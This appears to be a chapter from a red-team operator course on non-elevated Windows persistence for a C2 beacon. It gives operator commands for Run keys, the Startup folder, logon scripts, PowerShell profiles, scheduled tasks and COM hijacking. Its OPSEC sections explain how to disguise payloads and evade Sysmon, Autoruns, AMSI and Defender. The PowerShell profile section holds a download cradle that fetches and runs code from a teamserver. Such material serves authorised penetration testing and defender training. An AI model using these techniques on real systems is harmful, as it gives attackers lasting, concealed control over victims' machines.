# Host Persistence


Persistence maintains access to a compromised host across reboots, logoffs, and network disruptions. Without it, a lost Beacon means starting the initial access chain from scratch. This chapter covers non-elevated persistence mechanisms — techniques that work from a standard user context at medium integrity. Elevated persistence (requiring admin or SYSTEM) is covered separately.

Every persistence technique involves two components: a payload on disk (or in the registry) and a trigger mechanism that re-executes it. The choice of technique depends on the host's security posture, the user's behavior patterns, and the acceptable detection risk.


---


## Registry Run Keys


The Windows registry contains keys that auto-execute programs at user logon. Two keys exist under `HKCU`: `Run` persists across every reboot, while `RunOnce` self-deletes after its first execution.

| Key | Behavior |
| --- | --- |
| `HKCU\Software\Microsoft\Windows\CurrentVersion\Run` | Executes every logon, persists indefinitely |
| `HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce` | Executes once, then auto-deletes |
| `HKLM\Software\Microsoft\Windows\CurrentVersion\Run` | Executes for any user logon (requires admin to write) |

A common misconception is that HKLM autoruns execute as SYSTEM. They do not — an HKLM autorun triggers when any user logs in but runs under that user's context.

### Setting Up

Upload the payload to a plausible directory and rename it to blend in:

```
cd C:\Users\[user]\AppData\Local\Microsoft\WindowsApps
upload C:\Payloads\http_x64.exe
mv http_x64.exe updater.exe
```

Write the Run key:

```
reg_set HKCU Software\Microsoft\Windows\CurrentVersion\Run Updater REG_EXPAND_SZ %LOCALAPPDATA%\Microsoft\WindowsApps\updater.exe
```

Verify:

```
reg_query HKCU Software\Microsoft\Windows\CurrentVersion\Run Updater
```

### Cleanup

```
reg_delete HKCU Software\Microsoft\Windows\CurrentVersion\Run Updater
rm C:\Users\[user]\AppData\Local\Microsoft\WindowsApps\updater.exe
```

### OPSEC

- Registry modifications generate Sysmon Event ID 13 (registry value set). Use inconspicuous value names and plausible file paths.
- Autorun entries are trivially enumerable by defenders via `Autoruns.exe` or `reg query`. Blend with legitimate software naming conventions.
- The payload on disk is subject to AV scanning at write time and again at execution. Consider signed binaries or DLL side-loading chains.
- `Run` key entries appear in the Sysinternals Autoruns tool — this is one of the first places defenders check during triage.


---


## Startup Folder


Files placed in the user's startup folder execute automatically at logon. The folder path is `%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup`. Any executable, shortcut, or script dropped here runs under the user's context.

### Setting Up

```
cd C:\Users\[user]\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup
upload C:\Payloads\http_x64.exe
mv http_x64.exe updater.exe
```

### Cleanup

```
rm C:\Users\[user]\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\updater.exe
```

### OPSEC

- Files in the startup folder are visible to the user if they browse to the directory. Use a plausible filename.
- Dropping an unsigned EXE triggers Windows Defender scans. Consider a signed loader or a `.lnk` shortcut pointing to a payload staged elsewhere.
- LNK files can execute arbitrary commands while displaying a legitimate icon, making them less suspicious than raw executables.


---


## Logon Script


The `HKCU\Environment` registry key stores user environment variables. Adding a `UserInitMprLogonScript` value causes Windows to execute the specified program at every user logon. This technique is less well-known than Run keys and frequently evades basic autorun checks.

### Setting Up

Ensure the payload is already staged on disk, then set the logon script value:

```
reg_set HKCU Environment UserInitMprLogonScript REG_EXPAND_SZ %USERPROFILE%\AppData\Local\Microsoft\WindowsApps\updater.exe
```

### Cleanup

```
reg_delete HKCU Environment UserInitMprLogonScript
```

### OPSEC

- The `Environment` key is not checked by many autorun scanners — this provides better stealth than standard Run keys.
- The script executes before the desktop fully loads. If the payload blocks execution (waiting for user interaction or a slow C2 callback), the user may notice a logon delay. Use an asynchronous execution method.
- Sysmon Event ID 13 still captures the registry write. The advantage is in evasion of manual checks, not instrumented monitoring.


---


## PowerShell Profile


A PowerShell profile (`profile.ps1`) runs each time a user opens a PowerShell session. Developers use profiles to customize their shell environment — an attacker can create or modify a profile to execute arbitrary code.

| Profile Path | Scope |
| --- | --- |
| `$HOME\Documents\WindowsPowerShell\Profile.ps1` | Current user, Windows PowerShell |
| `$HOME\Documents\PowerShell\Profile.ps1` | Current user, PowerShell Core |

The profile script must not block, or the user will not receive a prompt until it finishes.

### Setting Up

Check if the profile directory exists; create it if missing:

```
mkdir C:\Users\[user]\Documents\WindowsPowerShell
```

Create the profile script with a non-blocking payload:

```powershell
$_ = Start-Job -ScriptBlock { iex (new-object net.webclient).downloadstring("http://[teamserver]/a") }
```

Upload to the target:

```
upload C:\Payloads\Profile.ps1
```

### Cleanup

```
rm C:\Users\[user]\Documents\WindowsPowerShell\Profile.ps1
```

### OPSEC

- Only triggers when the user opens PowerShell. Unreliable if the target rarely uses it. Best suited for developers, sysadmins, and other users who open PowerShell frequently.
- Script Block Logging (Event ID 4104) records the profile contents — the payload will be logged in plaintext if SBL is enabled.
- AMSI scans profile scripts at load time. Obfuscation or a download cradle may be needed to bypass it.
- If the user already has a profile, append to it rather than overwriting. Overwriting breaks their customizations and may alert them.


---


## Scheduled Tasks


The Windows Task Scheduler executes actions based on configurable triggers. User-level tasks (those that do not require `SYSTEM` or `HighestAvailable` run level) provide persistence without administrative privileges.

| Trigger Type | Use Case |
| --- | --- |
| `LogonTrigger` | Fires when a specific user logs in |
| `TimeTrigger` | Fires at a scheduled time (daily, weekly, hourly) |
| `IdleTrigger` | Fires when the system goes idle |

### Task XML Definition

```xml
<Task xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <Triggers>
    <LogonTrigger>
      <Enabled>true</Enabled>
      <UserId>[DOMAIN]\[user]</UserId>
    </LogonTrigger>
  </Triggers>
  <Principals>
    <Principal>
      <UserId>[DOMAIN]\[user]</UserId>
    </Principal>
  </Principals>
  <Settings>
    <AllowStartOnDemand>true</AllowStartOnDemand>
    <Enabled>true</Enabled>
  </Settings>
  <Actions>
    <Exec>
      <Command>%LOCALAPPDATA%\Microsoft\WindowsApps\updater.exe</Command>
    </Exec>
  </Actions>
</Task>
```

### Setting Up

Create the scheduled task using the `schtaskscreate` BOF:

```
schtaskscreate \Updater XML CREATE
```

The file dialog selects the XML definition file from the operator's machine.

### Cleanup

```
schtasksdelete \Updater
```

### OPSEC

- Task creation generates Event ID 4698 (Security) and Event ID 106 (Task Scheduler Operational). Use a plausible task name in a subfolder.
- Scheduled tasks are visible in `taskschd.msc` and via `schtasks /query` — defenders routinely audit these.
- XML-based creation via BOF avoids spawning `schtasks.exe`, reducing command-line logging artifacts.
- Tasks with generic names (`\Microsoft\Windows\Updater`) blend better than tasks in the root (`\MyPayload`).


---


## COM Hijacking


The Component Object Model (COM) is an interoperability standard that allows applications to reuse shared libraries. Each COM object is identified by a CLSID (a GUID) stored in the registry, with an `InProcServer32` or `LocalServer32` subkey pointing to the implementing DLL or EXE.

COM hijacking substitutes a legitimate COM reference with a malicious one, causing an application to load attacker-controlled code.

| Registry Hive | Scope | Priority |
| --- | --- | --- |
| `HKCU\Software\Classes\CLSID` | Current user | Higher (checked first) |
| `HKLM\Software\Classes\CLSID` | All users | Lower (fallback) |

If a CLSID exists only in HKLM, writing a matching entry in HKCU causes the user-level entry to take precedence. The application transparently loads the attacker's DLL.

### Hunting for Hijackable CLSIDs

Use Process Monitor (procmon) to find abandoned COM references. Apply filters:

| Filter | Value |
| --- | --- |
| Operation | `RegOpenKey` |
| Path contains | `InprocServer32` or `LocalServer32` |
| Result | `NAME NOT FOUND` |

Perform this analysis in a lab VM that replicates the target environment. Interact with the system to generate COM load events. Pay attention to load frequency — hijacking a CLSID that fires every few seconds spawns excessive callbacks.

The `MsCtfMonitor` task (CLSID `{01575CFE-9A55-4003-A5E1-F38D1EBDCBE1}`) triggers at user logon and is a well-known hijack candidate.

### Enumerating COM Tasks

```powershell
$Tasks = Get-ScheduledTask
foreach ($Task in $Tasks) {
  if ($Task.Actions.ClassId -ne $null) {
    if ($Task.Triggers.Enabled -eq $true) {
      if ($Task.Principal.GroupId -eq "Users") {
        Write-Host "Task:" $Task.TaskName
        Write-Host "CLSID:" $Task.Actions.ClassId
      }
    }
  }
}
```

### Exploitation

Verify the target CLSID exists in HKLM but not HKCU:

```powershell
Get-Item -Path "HKLM:\Software\Classes\CLSID\{AB8902B4-09CA-4bb6-B78D-A8F59079A8D5}\InprocServer32"
Get-Item -Path "HKCU:\Software\Classes\CLSID\{AB8902B4-09CA-4bb6-B78D-A8F59079A8D5}\InprocServer32"
```

Create the HKCU registry entries pointing to the payload DLL:

```powershell
New-Item -Path "HKCU:Software\Classes\CLSID" -Name "{AB8902B4-09CA-4bb6-B78D-A8F59079A8D5}"
New-Item -Path "HKCU:Software\Classes\CLSID\{AB8902B4-09CA-4bb6-B78D-A8F59079A8D5}" -Name "InprocServer32" -Value "C:\Payloads\http_x64.dll"
New-ItemProperty -Path "HKCU:Software\Classes\CLSID\{AB8902B4-09CA-4bb6-B78D-A8F59079A8D5}\InprocServer32" -Name "ThreadingModel" -Value "Both"
```

### Cleanup

```powershell
Remove-Item -Path "HKCU:Software\Classes\CLSID\{AB8902B4-09CA-4bb6-B78D-A8F59079A8D5}" -Recurse
```

### OPSEC

- COM hijacks do not appear in standard autorun checks unless the defender specifically enumerates `HKCU\Software\Classes\CLSID` — stealthier than Run keys.
- Hijacking a high-frequency CLSID spawns repeated callbacks and may crash the host. Always profile load frequency in a lab first.
- The DLL must export `DllGetClassObject` or proxy to the original COM server to avoid breaking application functionality.
- Sysmon Event ID 13 captures the hijack if monitoring covers `HKCU\Software\Classes\CLSID`.


---


## Choosing a Persistence Technique


The right technique depends on the environment:

| Scenario | Recommended Technique |
| --- | --- |
| Target opens PowerShell daily | PowerShell Profile |
| Minimal monitoring, quick setup needed | Registry Run Key |
| Defender/Sysmon watching Run keys | COM Hijacking or Logon Script |
| Need timer-based re-execution | Scheduled Task |
| Simple, no registry writes | Startup Folder |

In practice, deploying two independent persistence mechanisms on the same host provides redundancy. If one is discovered and removed, the other maintains access. Choose techniques with different trigger mechanisms (e.g., logon + timer) and different artifact types (e.g., registry + filesystem) to maximize resilience against partial cleanup.


---


## General OPSEC Considerations


- Every persistence technique leaves artifacts — the question is where and how visible they are. Registry-based techniques leave registry entries. Filesystem techniques leave files on disk. Both are subject to AV scanning and forensic analysis.
- Name payloads and registry values to match legitimate software present on the host. Generic names like `svchost.exe` or `updater.exe` work, but matching an actually-installed application's naming convention is better.
- Stage payloads in directories where similar files already exist. `%LOCALAPPDATA%\Microsoft\WindowsApps` is writable by the current user and already contains executables.
- Test persistence in a lab that matches the target's security stack before deploying. An untested technique that triggers an alert on first execution burns the access you're trying to preserve.
- Always document which persistence mechanisms are deployed on which hosts, including cleanup procedures. At the end of the engagement, every artifact must be removed.
